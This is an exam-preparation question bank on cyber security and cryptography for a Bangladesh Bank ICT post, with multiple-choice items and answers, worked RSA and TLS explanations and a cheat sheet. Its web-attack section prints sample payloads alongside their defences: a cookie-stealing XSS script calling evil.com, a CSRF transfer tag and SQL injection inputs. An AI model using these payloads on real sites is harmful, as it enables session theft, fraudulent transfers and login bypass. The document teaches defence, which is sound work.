# 🔐 Cyber Security & Cryptography: Question Bank for Bangladesh Bank AD (ICT)

> **Syllabus basis (from `wholesyllabus.png`, Topic 8):** CIA Triad, Authentication vs Authorization · Access Control · Symmetric vs Asymmetric Encryption · AES, DES, RSA · Hashing, SHA · Digital Signature, Digital Certificate · PKI, SSL/TLS · Firewall, IDS/IPS, VPN · Malware Types · Ransomware, Phishing, DoS/DDoS · SQL Injection, XSS, CSRF · MFA, Security Auditing
> (Reference texts: Stallings *Cryptography and Network Security*; Forouzan *Cryptography and Network Security*; Pfleeger *Security in Computing*; OWASP Top 10)
>
> **How to use:** Part A is the MCQ (Preliminary) bank. Click **Answer** to check yourself. Part B is the Written / Problem-solving bank with full model answers. Part C is a cheat sheet for the night before.
>
> ⭐ = very frequently asked  |  🧮 = numerical / trace problem (written exam favourite)

---

## 📑 Table of Contents

- [Part A: MCQ (Preliminary)](#part-a-mcq-preliminary)
  - [A1. Security Principles, AuthN, AuthZ, Access Control](#a1-security-principles-authn-authz-access-control)
  - [A2. Cryptography: Symmetric, Asymmetric, AES, DES, RSA](#a2-cryptography-symmetric-asymmetric-aes-des-rsa)
  - [A3. Hashing, Digital Signature, Certificates, PKI, TLS](#a3-hashing-digital-signature-certificates-pki-tls)
  - [A4. Network Security: Firewall, IDS/IPS, VPN](#a4-network-security-firewall-idsips-vpn)
  - [A5. Malware and Attacks](#a5-malware-and-attacks)
  - [A6. Web Attacks, MFA, Auditing](#a6-web-attacks-mfa-auditing)
- [Part B: Written & Problem-Solving Questions](#part-b-written--problem-solving-questions)
- [Part C: Last-Minute Cheat Sheet](#part-c-last-minute-cheat-sheet)

---

# Part A: MCQ (Preliminary)

## A1. Security Principles, AuthN, AuthZ, Access Control

**1.** ⭐ The CIA triad stands for:
- (a) Confidentiality, Integrity, Availability
- (b) Control, Identity, Access
- (c) Cryptography, Integrity, Authentication
- (d) Confidentiality, Identity, Authorization

<details><summary>Answer</summary>

**(a).** Extended goals: Authenticity, Accountability, **Non-repudiation**.
</details>

**2.** ⭐ A DDoS attack primarily violates:
- (a) Confidentiality
- (b) Integrity
- (c) Availability
- (d) Non-repudiation

<details><summary>Answer</summary>

**(c) Availability.** Eavesdropping → confidentiality; tampering → integrity.
</details>

**3.** ⭐ Authentication answers ______, authorization answers ______.
- (a) "What can you do?", "Who are you?"
- (b) "Who are you?", "What are you allowed to do?"
- (c) "Where are you?", "When?"
- (d) Both answer "Who are you?"

<details><summary>Answer</summary>

**(b).** Authentication comes **first**, then authorization. AAA = Authentication, Authorization, Accounting.
</details>

**4.** A fingerprint scan is an example of authentication by:
- (a) Something you know
- (b) Something you have
- (c) Something you are
- (d) Somewhere you are

<details><summary>Answer</summary>

**(c) Something you are** (biometric). Know = password/PIN; Have = smart card, OTP token, phone.
</details>

**5.** ⭐ An access-control model where the owner decides who can access a resource is:
- (a) MAC
- (b) DAC
- (c) RBAC
- (d) ABAC

<details><summary>Answer</summary>

**(b) DAC (Discretionary).** MAC (Mandatory) = system-enforced labels (Top Secret/Secret), used by military (Bell-LaPadula). RBAC = permissions via roles (most common in banks). ABAC = attribute/policy-based.
</details>

**6.** The Bell-LaPadula model enforces:
- (a) Integrity: no read down, no write up
- (b) Confidentiality: no read up, no write down
- (c) Availability
- (d) Non-repudiation

<details><summary>Answer</summary>

**(b) Confidentiality** ("simple security property": no read up; "*-property": no write down). **Biba** is the integrity model (no read down, no write up).
</details>

**7.** ⭐ Granting a user only the permissions needed to do their job is the principle of:
- (a) Defense in depth
- (b) Least privilege
- (c) Separation of duties
- (d) Security through obscurity

<details><summary>Answer</summary>

**(b) Least privilege.** Separation of duties = no single person controls a whole critical process (maker-checker in banking). Defense in depth = multiple layers of controls.
</details>

**8.** Non-repudiation ensures that:
- (a) Data is encrypted
- (b) A sender cannot deny having sent a message
- (c) The system is always available
- (d) Passwords are strong

<details><summary>Answer</summary>

**(b)** Provided by **digital signatures**.
</details>

## A2. Cryptography: Symmetric, Asymmetric, AES, DES, RSA

**9.** ⭐ In symmetric-key cryptography:
- (a) Different keys are used for encryption and decryption
- (b) The same secret key is used for encryption and decryption
- (c) No key is used
- (d) Only hashing is used

<details><summary>Answer</summary>

**(b) Same key.** Fast; problem is **key distribution**. Examples: DES, 3DES, AES, Blowfish, RC4, ChaCha20.
</details>

**10.** ⭐ 🧮 How many keys are needed for n = 100 users to communicate pairwise using symmetric cryptography?
- (a) 100
- (b) 200
- (c) 4950
- (d) 10000

<details><summary>Answer</summary>

**(c) 4950** = n(n − 1)/2 = 100 × 99 / 2. With asymmetric cryptography: **2n = 200** keys (one key pair per user).
</details>

**11.** ⭐ DES uses a key of effective length:
- (a) 64 bits
- (b) 56 bits
- (c) 128 bits
- (d) 256 bits

<details><summary>Answer</summary>

**(b) 56 bits** (64 bits including 8 parity bits), 64-bit block, **16 rounds**, Feistel structure. Broken by brute force (1998/99).
</details>

**12.** ⭐ AES has a block size of ______ and key sizes of ______.
- (a) 64 bits; 56 bits
- (b) 128 bits; 128, 192 or 256 bits
- (c) 256 bits; 512 bits
- (d) 128 bits; 64 bits only

<details><summary>Answer</summary>

**(b).** Rounds: **10 / 12 / 14** for 128/192/256-bit keys. Based on **Rijndael** (Daemen & Rijmen), a substitution-permutation network (not Feistel). Round steps: SubBytes, ShiftRows, MixColumns, AddRoundKey.
</details>

**13.** Triple DES with three independent keys has a nominal key length of:
- (a) 56 bits
- (b) 112 bits
- (c) 168 bits
- (d) 192 bits

<details><summary>Answer</summary>

**(c) 168 bits** (effective security ≈ 112 bits due to meet-in-the-middle). Operation: Encrypt-Decrypt-Encrypt (EDE).
</details>

**14.** ⭐ In public-key cryptography, to send a confidential message to Bob, Alice encrypts with:
- (a) Alice's private key
- (b) Alice's public key
- (c) Bob's public key
- (d) Bob's private key

<details><summary>Answer</summary>

**(c) Bob's public key;** only Bob's private key can decrypt. For a **signature**, Alice uses **her own private key**, and anyone verifies with her public key.
</details>

**15.** ⭐ The security of RSA is based on the difficulty of:
- (a) Discrete logarithm
- (b) Factoring large integers (product of two primes)
- (c) Sorting
- (d) Hash collisions

<details><summary>Answer</summary>

**(b) Integer factorization.** Diffie-Hellman, ElGamal, DSA rely on **discrete logarithm**; ECC on elliptic-curve discrete log.
</details>

**16.** 🧮 In RSA with p = 5 and q = 11, φ(n) is:
- (a) 55
- (b) 40
- (c) 16
- (d) 50

<details><summary>Answer</summary>

**(b) 40:** n = 55, φ(n) = (p − 1)(q − 1) = 4 × 10 = 40.
</details>

**17.** Diffie-Hellman is used for:
- (a) Digital signatures
- (b) Key exchange over an insecure channel
- (c) Hashing
- (d) Encrypting bulk data

<details><summary>Answer</summary>

**(b) Key exchange.** Vulnerable to **man-in-the-middle** without authentication.
</details>

**18.** 🧮 Caesar cipher with shift 3: "BANK" becomes:
- (a) EDQN
- (b) YXKH
- (c) CBOL
- (d) EDNQ

<details><summary>Answer</summary>

**(a) EDQN:** B→E, A→D, N→Q, K→N. A substitution (monoalphabetic) cipher; transposition ciphers rearrange letters instead.
</details>

**19.** The only theoretically unbreakable cipher (if used correctly) is:
- (a) AES-256
- (b) One-Time Pad
- (c) RSA-4096
- (d) Vigenère

<details><summary>Answer</summary>

**(b) One-Time Pad:** truly random key, as long as the message, used once (Shannon's perfect secrecy).
</details>

**20.** ECC achieves security comparable to RSA with:
- (a) Much longer keys
- (b) Much shorter keys (e.g. 256-bit ECC ≈ 3072-bit RSA)
- (c) No keys
- (d) Symmetric keys only

<details><summary>Answer</summary>

**(b) Shorter keys** → faster, less power; popular in mobile and TLS (ECDHE, ECDSA).
</details>

## A3. Hashing, Digital Signature, Certificates, PKI, TLS

**21.** ⭐ A cryptographic hash function should NOT be:
- (a) One-way
- (b) Collision resistant
- (c) Reversible
- (d) Fixed-length output

<details><summary>Answer</summary>

**(c) Reversible.** Properties: preimage resistance, second-preimage resistance, collision resistance, avalanche effect.
</details>

**22.** ⭐ Output size of SHA-256 and MD5 respectively:
- (a) 256 bits, 128 bits
- (b) 160 bits, 128 bits
- (c) 256 bits, 160 bits
- (d) 512 bits, 64 bits

<details><summary>Answer</summary>

**(a) 256 bits and 128 bits.** SHA-1 = 160 bits (broken, SHAttered 2017). MD5 = broken (collisions). SHA-512 = 512 bits. SHA-3 = Keccak.
</details>

**23.** ⭐ A digital signature provides:
- (a) Confidentiality only
- (b) Authentication, integrity and non-repudiation
- (c) Availability
- (d) Compression

<details><summary>Answer</summary>

**(b).** Not confidentiality (the message can still be read). Sign = hash the message, encrypt hash with **sender's private key**.
</details>

**24.** HMAC provides:
- (a) Non-repudiation
- (b) Integrity and authentication using a shared secret key
- (c) Encryption
- (d) Key exchange

<details><summary>Answer</summary>

**(b).** MAC uses a shared key, so either party could have created it → **no non-repudiation**.
</details>

**25.** ⭐ Digital certificates follow the standard:
- (a) X.25
- (b) X.509
- (c) X.400
- (d) IEEE 802.11

<details><summary>Answer</summary>

**(b) X.509.** Contains subject name, subject's **public key**, issuer (CA), validity period, serial number, CA's **signature**.
</details>

**26.** In PKI, the entity that issues and signs certificates is the:
- (a) RA
- (b) CA
- (c) DNS
- (d) KDC

<details><summary>Answer</summary>

**(b) Certificate Authority.** RA (Registration Authority) verifies identity before the CA issues. Revocation: **CRL** or **OCSP**.
</details>

**27.** Salting a password before hashing mainly defends against:
- (a) DDoS
- (b) Rainbow-table and pre-computed dictionary attacks
- (c) Phishing
- (d) SQL injection

<details><summary>Answer</summary>

**(b).** Use slow password hashes: **bcrypt, scrypt, Argon2, PBKDF2**.
</details>

**28.** ⭐ In TLS, asymmetric cryptography is mainly used for ______ and symmetric for ______.
- (a) Bulk data; key exchange
- (b) Key exchange & authentication; bulk data encryption
- (c) Compression; hashing
- (d) Nothing; everything

<details><summary>Answer</summary>

**(b)** Hybrid design: public key is slow, symmetric is fast. HTTPS = HTTP over TLS (port 443). TLS 1.3 removed RSA key exchange; uses (EC)DHE for forward secrecy.
</details>

**29.** Perfect Forward Secrecy means:
- (a) Keys never expire
- (b) Compromise of the long-term private key does not reveal past session keys
- (c) Encryption is unbreakable
- (d) Certificates are free

<details><summary>Answer</summary>

**(b)** Achieved with **ephemeral Diffie-Hellman** (DHE/ECDHE).
</details>

## A4. Network Security: Firewall, IDS/IPS, VPN

**30.** ⭐ A firewall that tracks the state of connections is a:
- (a) Packet-filtering firewall
- (b) Stateful inspection firewall
- (c) Application gateway
- (d) Circuit-level gateway

<details><summary>Answer</summary>

**(b) Stateful.** Packet filter = stateless, checks headers (IP, port, protocol) at L3/L4. Application gateway (proxy) = L7. Next-Generation Firewall (NGFW) = DPI + IPS + app awareness.
</details>

**31.** ⭐ The network segment between the internal network and the Internet that hosts public servers is the:
- (a) VLAN
- (b) DMZ
- (c) Intranet
- (d) Honeypot

<details><summary>Answer</summary>

**(b) DMZ** (demilitarized zone): web, mail, DNS servers.
</details>

**32.** ⭐ IDS vs IPS:
- (a) IDS blocks; IPS only alerts
- (b) IDS detects and alerts (passive); IPS sits inline and blocks (active)
- (c) Both are the same
- (d) IPS is a type of antivirus

<details><summary>Answer</summary>

**(b).** Detection methods: **signature-based** (known attacks, low false positive) and **anomaly-based** (unknown/zero-day, more false positives). NIDS vs HIDS by location.
</details>

**33.** An alarm raised by an IDS for legitimate traffic is a:
- (a) True positive
- (b) False positive
- (c) False negative
- (d) True negative

<details><summary>Answer</summary>

**(b) False positive.** False negative = a real attack missed (more dangerous).
</details>

**34.** ⭐ IPsec's ESP protocol provides:
- (a) Only authentication
- (b) Confidentiality (encryption) plus integrity/authentication
- (c) Only compression
- (d) Routing

<details><summary>Answer</summary>

**(b)** ESP = encryption + optional authentication. **AH** = integrity + authentication only (no encryption). Modes: **transport** (payload only, host-to-host) and **tunnel** (whole packet, site-to-site VPN). Key exchange: **IKE**.
</details>

**35.** A decoy system designed to attract and study attackers is a:
- (a) DMZ
- (b) Honeypot
- (c) Proxy
- (d) Bastion host

<details><summary>Answer</summary>

**(b) Honeypot** (network of them = honeynet). Bastion host = hardened system exposed to attacks (e.g. firewall host).
</details>

**36.** A SIEM system is used for:
- (a) Encrypting disks
- (b) Collecting, correlating and analyzing security logs/events in real time
- (c) Load balancing
- (d) Code compilation

<details><summary>Answer</summary>

**(b)** Security Information and Event Management (e.g. Splunk, QRadar), core of a SOC.
</details>

## A5. Malware and Attacks

**37.** ⭐ Malware that self-replicates across networks without attaching to a host program is a:
- (a) Virus
- (b) Worm
- (c) Trojan
- (d) Rootkit

<details><summary>Answer</summary>

**(b) Worm** (e.g. WannaCry, Morris). **Virus** needs a host file and user action. **Trojan** disguises as legitimate software; doesn't self-replicate.
</details>

**38.** ⭐ Malware that encrypts victim data and demands payment is:
- (a) Spyware
- (b) Adware
- (c) Ransomware
- (d) Keylogger

<details><summary>Answer</summary>

**(c) Ransomware** (WannaCry 2017, exploiting SMB EternalBlue). Best defense: **offline/immutable backups**, patching, least privilege.
</details>

**39.** Malware that hides its presence and gives privileged access, often modifying the OS kernel, is a:
- (a) Rootkit
- (b) Worm
- (c) Logic bomb
- (d) Botnet

<details><summary>Answer</summary>

**(a) Rootkit.** Logic bomb = triggers on a condition/date. Botnet = network of compromised "zombie" machines controlled by C&C.
</details>

**40.** ⭐ An email that appears to come from a bank and asks the user to verify account details on a fake site is:
- (a) Spoofing only
- (b) Phishing
- (c) Pharming
- (d) Vishing

<details><summary>Answer</summary>

**(b) Phishing.** Spear phishing = targeted; Whaling = targets executives; Vishing = voice; Smishing = SMS; **Pharming** = redirecting users via DNS poisoning/hosts file.
</details>

**41.** A SYN flood attack exploits:
- (a) The DNS cache
- (b) The TCP three-way handshake (half-open connections)
- (c) SQL queries
- (d) ARP tables

<details><summary>Answer</summary>

**(b).** Defense: SYN cookies, rate limiting. Other DoS: Ping of Death, Smurf (ICMP broadcast amplification), DNS/NTP amplification.
</details>

**42.** An attacker secretly relays and possibly alters communication between two parties:
- (a) Replay attack
- (b) Man-in-the-middle attack
- (c) Brute force
- (d) Dictionary attack

<details><summary>Answer</summary>

**(b) MITM** (e.g. ARP spoofing, rogue Wi-Fi). Replay = re-sending captured valid data (defense: nonces, timestamps).
</details>

**43.** Tricking people into revealing confidential information through psychological manipulation is:
- (a) Social engineering
- (b) Cryptanalysis
- (c) Sniffing
- (d) Fuzzing

<details><summary>Answer</summary>

**(a) Social engineering:** phishing, pretexting, baiting, tailgating, quid pro quo.
</details>

**44.** An attack exploiting a vulnerability unknown to the vendor (no patch available) is a:
- (a) Zero-day attack
- (b) Brute-force attack
- (c) Replay attack
- (d) Birthday attack

<details><summary>Answer</summary>

**(a) Zero-day.** APT (Advanced Persistent Threat) = long-term stealthy targeted campaign (e.g. the 2016 Bangladesh Bank SWIFT heist by the Lazarus group).
</details>

## A6. Web Attacks, MFA, Auditing

**45.** ⭐ The input `' OR '1'='1` in a login form is an attempt at:
- (a) XSS
- (b) SQL Injection
- (c) CSRF
- (d) Buffer overflow

<details><summary>Answer</summary>

**(b) SQL Injection.** Best defense: **parameterized queries / prepared statements**, plus input validation, least-privilege DB accounts, WAF.
</details>

**46.** ⭐ Injecting a malicious script into a web page viewed by other users is:
- (a) CSRF
- (b) XSS (Cross-Site Scripting)
- (c) SQLi
- (d) Clickjacking

<details><summary>Answer</summary>

**(b) XSS.** Types: Stored (persistent), Reflected, DOM-based. Defense: output encoding/escaping, Content Security Policy (CSP), HttpOnly cookies.
</details>

**47.** ⭐ An attack forcing a logged-in user's browser to submit an unwanted request (e.g. fund transfer) is:
- (a) XSS
- (b) CSRF
- (c) SSRF
- (d) Session fixation

<details><summary>Answer</summary>

**(b) CSRF** (Cross-Site Request Forgery). Defense: anti-CSRF tokens, `SameSite` cookies, re-authentication for sensitive actions, checking Origin/Referer.
</details>

**48.** ⭐ Password + OTP sent to a mobile phone is an example of:
- (a) Single-factor authentication
- (b) Two-factor / multi-factor authentication
- (c) Biometric authentication
- (d) Single sign-on

<details><summary>Answer</summary>

**(b) 2FA/MFA** (know + have). Password + security question = still single-factor (both "know"). OTP types: TOTP (time-based, RFC 6238), HOTP (counter-based).
</details>

**49.** Writing more data into a buffer than it can hold, overwriting adjacent memory, is a:
- (a) Race condition
- (b) Buffer overflow
- (c) Integer underflow only
- (d) Memory leak

<details><summary>Answer</summary>

**(b) Buffer overflow.** Defenses: bounds checking, ASLR, DEP/NX bit, stack canaries, safe languages.
</details>

**50.** The OWASP Top 10 is a list of the most critical:
- (a) Network protocols
- (b) Web application security risks
- (c) Programming languages
- (d) Antivirus products

<details><summary>Answer</summary>

**(b).** 2021 list starts with **A01 Broken Access Control**, A02 Cryptographic Failures, A03 Injection.
</details>

**51.** Authorized simulated attack on a system to evaluate its security is:
- (a) Vulnerability scanning
- (b) Penetration testing
- (c) Auditing
- (d) Patching

<details><summary>Answer</summary>

**(b) Penetration testing** (black/grey/white-box). Vulnerability assessment identifies weaknesses without exploiting them.
</details>

**52.** A security audit mainly:
- (a) Writes new code
- (b) Systematically evaluates controls, policies and logs against a standard (e.g. ISO 27001, PCI DSS)
- (c) Removes malware
- (d) Configures routers

<details><summary>Answer</summary>

**(b).** ISO/IEC 27001 = ISMS standard; PCI DSS = card industry; Bangladesh Bank publishes ICT Security Guidelines for banks.
</details>

---

# Part B: Written & Problem-Solving Questions

> 💡 **Written exam tip:** Draw a **sender → receiver diagram** for any digital signature / certificate / TLS answer. For RSA, show every step (choose p, q → n → φ(n) → e → d → encrypt → decrypt).

---

### Q1. ⭐⭐⭐ Explain the CIA triad with banking examples and threats.

| Principle | Meaning | Banking example | Threats | Controls |
|---|---|---|---|---|
| **Confidentiality** | Only authorized parties can read data | Customer account balances, card numbers | Eavesdropping, data breach, shoulder surfing | Encryption, access control, MFA, data masking |
| **Integrity** | Data is accurate and unaltered | A transfer of 5,000 Tk must not become 50,000 Tk | MITM tampering, SQLi, insider fraud | Hashing, digital signatures, MAC, checksums, maker-checker, audit logs |
| **Availability** | Systems/data accessible when needed | Internet banking & ATM 24/7 | DDoS, ransomware, hardware failure, disasters | Redundancy, backups, DR site, load balancing, anti-DDoS |

Additional: **Authenticity**, **Non-repudiation** (digital signatures prove a customer authorized a transaction), **Accountability** (logs, audit trails).

---

### Q2. ⭐⭐⭐ Differentiate Symmetric and Asymmetric encryption.

| Point | Symmetric | Asymmetric |
|---|---|---|
| Keys | One shared secret key | Key pair: public + private |
| Speed | Fast (suitable for bulk data) | Slow (100–1000× slower) |
| Key distribution | Hard (must be shared securely) | Easy (public key can be published) |
| Number of keys (n users) | n(n − 1)/2 | 2n |
| Services | Confidentiality | Confidentiality, key exchange, digital signature, non-repudiation |
| Key length (similar security) | 128 bits (AES) | 3072 bits (RSA) / 256 bits (ECC) |
| Examples | DES, 3DES, AES, Blowfish, RC4, ChaCha20 | RSA, Diffie-Hellman, ElGamal, DSA, ECC |

**In practice (hybrid):** asymmetric crypto exchanges a random symmetric session key, which then encrypts the data (TLS, PGP).

---

### Q3. ⭐⭐⭐ 🧮 RSA: Given p = 3, q = 11, e = 7, encrypt M = 5 and decrypt it.

**Key generation:**
1. n = p × q = 3 × 11 = **33**
2. φ(n) = (p − 1)(q − 1) = 2 × 10 = **20**
3. e = 7; check gcd(7, 20) = 1 ✔
4. d = e⁻¹ mod φ(n): find d with 7d ≡ 1 (mod 20). 7 × 3 = 21 ≡ 1 → **d = 3**

Public key = (e, n) = **(7, 33)**; Private key = (d, n) = **(3, 33)**.

**Encryption:** C = M^e mod n = 5⁷ mod 33
- 5² = 25
- 5⁴ = 25² = 625 mod 33 = 625 − 594 = 31
- 5⁷ = 5⁴ × 5² × 5 = 31 × 25 × 5 = 3875 mod 33: 33 × 117 = 3861 → 3875 − 3861 = **14**

**C = 14**

**Decryption:** M = C^d mod n = 14³ mod 33 = 2744 mod 33: 33 × 83 = 2739 → 2744 − 2739 = **5** ✔

**Signature (same keys):** S = M^d mod n; verify M = S^e mod n.

**Why secure:** knowing n = 33 an attacker needs p and q to compute φ(n) and d; for 2048-bit n, factoring is infeasible.

---

### Q4. ⭐⭐⭐ Explain how a digital signature works. How does it differ from a digital certificate?

```
SENDER (Alice)                                         RECEIVER (Bob)
Message M ──► Hash (SHA-256) ──► H(M)                  M ─► Hash ─► H1
                                  │                                     │
                                  ▼                                     ▼ compare
                    Encrypt with Alice's PRIVATE key          H2 ◄─ Decrypt S with Alice's
                                  │                                PUBLIC key
                                  ▼                                     ▲
                        Signature S ────────── M + S ──────────────────┘
```

- **H1 = H2** → message not altered (**integrity**), created by Alice (**authentication**), Alice cannot deny it (**non-repudiation**).
- Hashing first makes signing fast (sign a fixed-size digest, not the whole message).

| Point | Digital Signature | Digital Certificate |
|---|---|---|
| Purpose | Prove authenticity/integrity of a message | Bind a public key to an identity |
| Created by | Sender with own private key | Certificate Authority (CA) |
| Contains | Encrypted hash | Subject, public key, issuer, validity, serial, CA's signature |
| Standard | DSS (DSA, RSA-PSS, ECDSA) | X.509 |
| Question answered | "Did Alice sign this?" | "Is this really Alice's public key?" |

---

### Q5. ⭐⭐ Explain PKI and the SSL/TLS handshake.

**PKI components:** Certificate Authority (CA), Registration Authority (RA), certificates (X.509), certificate repository, revocation (CRL / OCSP), policies. **Chain of trust:** Root CA (self-signed, in browser/OS trust store) → Intermediate CA → Server certificate.

**TLS 1.2 handshake (RSA/ECDHE simplified):**
```
Client                                         Server
  │── ClientHello (versions, cipher suites, random) ──►│
  │◄── ServerHello (chosen suite, random) ─────────────│
  │◄── Certificate (server's X.509) ───────────────────│
  │◄── ServerKeyExchange (ECDHE params, signed) ───────│
  │◄── ServerHelloDone ────────────────────────────────│
  │ verify cert chain, hostname, expiry, revocation    │
  │── ClientKeyExchange (client ECDHE public) ────────►│
  │   both derive pre-master → master → session keys   │
  │── ChangeCipherSpec, Finished (encrypted) ─────────►│
  │◄── ChangeCipherSpec, Finished ─────────────────────│
  │═══════ Application data (AES-GCM, symmetric) ══════│
```

**TLS 1.3 improvements:** 1-RTT handshake (0-RTT resumption), only forward-secret (EC)DHE key exchange, removed weak ciphers (RC4, 3DES, SHA-1, static RSA), encrypts more of the handshake.

**Services:** server authentication (and optionally client), confidentiality, integrity.

---

### Q6. ⭐⭐⭐ Explain types of firewall. Differentiate Firewall, IDS and IPS.

| Firewall type | OSI layer | How it works | Pros / Cons |
|---|---|---|---|
| Packet filtering | L3/L4 | ACL on src/dst IP, port, protocol; stateless | Fast, cheap / no context, spoofable |
| Stateful inspection | L3/L4 | Tracks connection state table | Better security / more resources |
| Circuit-level gateway | L5 | Validates TCP/UDP sessions (SOCKS) | Hides internal network / no content check |
| Application proxy | L7 | Inspects application content | Deep inspection / slower |
| Next-Gen (NGFW) | L3–L7 | DPI, app awareness, IPS, user identity, TLS inspection | Comprehensive / costly |
| WAF | L7 (HTTP) | Blocks SQLi, XSS, etc. | Protects web apps |

| Point | Firewall | IDS | IPS |
|---|---|---|---|
| Function | Allow/deny traffic by rules | Detect & alert | Detect & block |
| Placement | Network perimeter, inline | Out-of-band (SPAN port/tap) | Inline |
| Action | Prevent | Passive | Active |
| Basis | Rules (IP, port, app) | Signatures / anomalies | Signatures / anomalies |
| Risk | Misconfiguration | Alert fatigue | False positives block legit traffic |

**Typical bank design:** Internet → edge router → external firewall → DMZ (web, mail) → internal firewall → IPS → core network; SIEM collecting logs.

---

### Q7. ⭐⭐ What is a VPN? Explain its types and protocols.

**VPN:** an encrypted tunnel over a public network giving confidentiality, integrity and authentication.

| Type | Use |
|---|---|
| **Remote-access VPN** | An employee's laptop connects to the bank network (SSL VPN or IPsec client) |
| **Site-to-site VPN** | Branch office network ↔ head office network over the Internet (IPsec tunnel mode) |

| Protocol | Notes |
|---|---|
| **IPsec** | L3; AH (integrity/auth) + ESP (encryption); transport vs tunnel mode; IKE for keys |
| **SSL/TLS VPN** | L4–7; browser-based or client; works through firewalls (443) |
| **WireGuard** | Modern, small code base, fast |
| PPTP | Obsolete, insecure |
| L2TP/IPsec | L2 tunnelling + IPsec encryption |

---

### Q8. ⭐⭐⭐ Explain SQL Injection, XSS and CSRF with prevention.

**(a) SQL Injection**
```sql
-- vulnerable code
query = "SELECT * FROM users WHERE user='" + u + "' AND pass='" + p + "'";
-- input u = admin' --
SELECT * FROM users WHERE user='admin' --' AND pass='x'   -- password check commented out
```
**Prevention:** prepared statements / parameterized queries, stored procedures (parameterized), input validation (allow-list), least-privilege DB accounts, error messages that reveal nothing, WAF.
```java
PreparedStatement ps = con.prepareStatement("SELECT * FROM users WHERE user=? AND pass=?");
ps.setString(1, u); ps.setString(2, p);
```

**(b) Cross-Site Scripting (XSS):** attacker's script runs in the victim's browser in the context of a trusted site.
```html
<!-- comment stored on the site -->
<script>fetch('https://evil.com/?c=' + document.cookie)</script>
```
Types: **Stored**, **Reflected** (in URL parameter), **DOM-based**. **Prevention:** context-aware output encoding (`&lt;script&gt;`), input validation, Content Security Policy, `HttpOnly` cookies, framework auto-escaping.

**(c) Cross-Site Request Forgery (CSRF):** a malicious site makes the victim's browser send an authenticated request to the bank.
```html
<img src="https://bank.com/transfer?to=attacker&amount=50000">
```
**Prevention:** unpredictable anti-CSRF token per form/session, `SameSite=Strict/Lax` cookies, re-authentication/OTP for transfers, use POST for state changes, verify Origin header.

| | SQLi | XSS | CSRF |
|---|---|---|---|
| Target | Database (server) | Other users' browsers | Logged-in user's session |
| Exploits | Unsanitized input in SQL | Unescaped output in HTML | Browser auto-sending cookies |
| Key defense | Parameterized queries | Output encoding, CSP | CSRF token, SameSite |

---

### Q9. ⭐⭐ Differentiate Virus, Worm, Trojan, Ransomware, Spyware, Rootkit.

| Malware | Replicates? | Needs host/user action? | Main effect | Example |
|---|---|---|---|---|
| **Virus** | Yes | Yes (attaches to file) | Corrupts files/system | ILOVEYOU (also worm), CIH |
| **Worm** | Yes, self-propagates over network | No | Consumes bandwidth, spreads payload | Morris, WannaCry, Conficker |
| **Trojan** | No | Yes (user installs disguised program) | Backdoor, data theft | Zeus (banking trojan), Emotet |
| **Ransomware** | Varies | Varies | Encrypts data, demands ransom | WannaCry, LockBit |
| **Spyware / Keylogger** | No | Usually | Steals info, records keystrokes | Pegasus |
| **Rootkit** | No | — | Hides attacker presence with high privilege | Sony BMG rootkit |
| **Adware** | No | — | Unwanted advertisements | — |
| **Logic bomb** | No | — | Triggers on date/condition | Insider sabotage |
| **Botnet** | Yes (via worm/trojan) | — | DDoS, spam via zombies | Mirai (IoT) |

**Defences:** anti-malware/EDR, patching, least privilege, email filtering, application allow-listing, user awareness training, offline backups.

---

### Q10. ⭐⭐ Explain DoS and DDoS attacks and mitigation.

**DoS:** a single source overwhelms a target. **DDoS:** many distributed sources (botnet), harder to block.

| Category | Examples |
|---|---|
| Volumetric | UDP flood, ICMP flood, DNS/NTP/memcached amplification |
| Protocol | SYN flood, Ping of Death, Smurf, fragmentation attacks |
| Application layer (L7) | HTTP GET/POST flood, Slowloris |

**SYN flood:** attacker sends many SYNs with spoofed IPs; server allocates half-open connections and waits for ACKs that never arrive → backlog full.

**Mitigation:** SYN cookies, rate limiting, ingress/egress filtering (BCP 38), blackholing/sinkholing, scrubbing centers / CDN (Cloudflare, Akamai), anycast, WAF for L7, over-provisioned bandwidth, incident response plan.

---

### Q11. ⭐⭐ What is MFA? Why is it important in banking?

**MFA:** authentication requiring ≥ 2 independent factor categories:

| Factor | Examples |
|---|---|
| Something you **know** | Password, PIN |
| Something you **have** | Smart card, hardware token, phone (OTP/TOTP app, push) |
| Something you **are** | Fingerprint, face, iris |
| (Somewhere you are / something you do) | Geolocation, typing pattern |

**Importance:** stolen or phished passwords alone are not enough; reduces account takeover; required by regulators for internet banking and high-value transactions (e.g. OTP for transfers, card + PIN at ATM = 2FA).

**Weaknesses:** SMS OTP vulnerable to SIM swap and real-time phishing; stronger options are FIDO2/WebAuthn hardware keys and push with number matching.

---

### Q12. ⭐ What is security auditing? What should a bank's IT audit cover?

**Security audit:** systematic, independent evaluation of an organization's information-system controls against policies and standards.

**Scope for a bank:**
- Access control review (user accounts, privileged access, segregation of duties, dormant accounts)
- Log management (audit trails retained, reviewed via SIEM)
- Network security (firewall rules, patch level, vulnerability scans, pen-test results)
- Change management and SDLC controls
- Backup, BCP and DR testing
- Physical security of data center
- Compliance: ISO/IEC 27001, PCI DSS (cards), SWIFT CSP, Bangladesh Bank ICT Security Guideline

**Types:** internal vs external; compliance vs technical; continuous auditing via automated tools.

---

# Part C: Last-Minute Cheat Sheet

- **CIA:** Confidentiality (encryption), Integrity (hash, signature), Availability (redundancy). + Authenticity, Non-repudiation, Accountability.
- **AAA:** Authentication (who) → Authorization (what) → Accounting (logs).
- **Factors:** know / have / are. MFA = 2+ **different** categories.
- **Access control:** DAC (owner), MAC (labels; Bell-LaPadula = confidentiality, no read up/no write down; Biba = integrity), RBAC (roles), ABAC (attributes).
- **Principles:** least privilege, separation of duties, defense in depth, fail-safe defaults, need-to-know.
- **Symmetric keys for n users:** n(n − 1)/2. **Asymmetric:** 2n.
- **DES:** 64-bit block, 56-bit key, 16 rounds, Feistel. **3DES:** EDE, 168-bit (≈112 effective). **AES:** 128-bit block, 128/192/256 keys, 10/12/14 rounds, SPN (Rijndael).
- **Block cipher modes:** ECB (insecure, patterns), CBC (IV, chaining), CTR, GCM (authenticated encryption).
- **RSA:** n = pq, φ = (p − 1)(q − 1), gcd(e, φ) = 1, d = e⁻¹ mod φ; C = M^e mod n, M = C^d mod n. Security = factoring.
- **DH:** key exchange; discrete log; vulnerable to MITM without auth. **ECC:** short keys.
- **Confidential to Bob** → Bob's public key. **Sign** → sender's private key.
- **Hash sizes:** MD5 128, SHA-1 160, SHA-256 256, SHA-512 512. MD5 and SHA-1 broken.
- **Password storage:** salt + slow hash (bcrypt, scrypt, Argon2, PBKDF2).
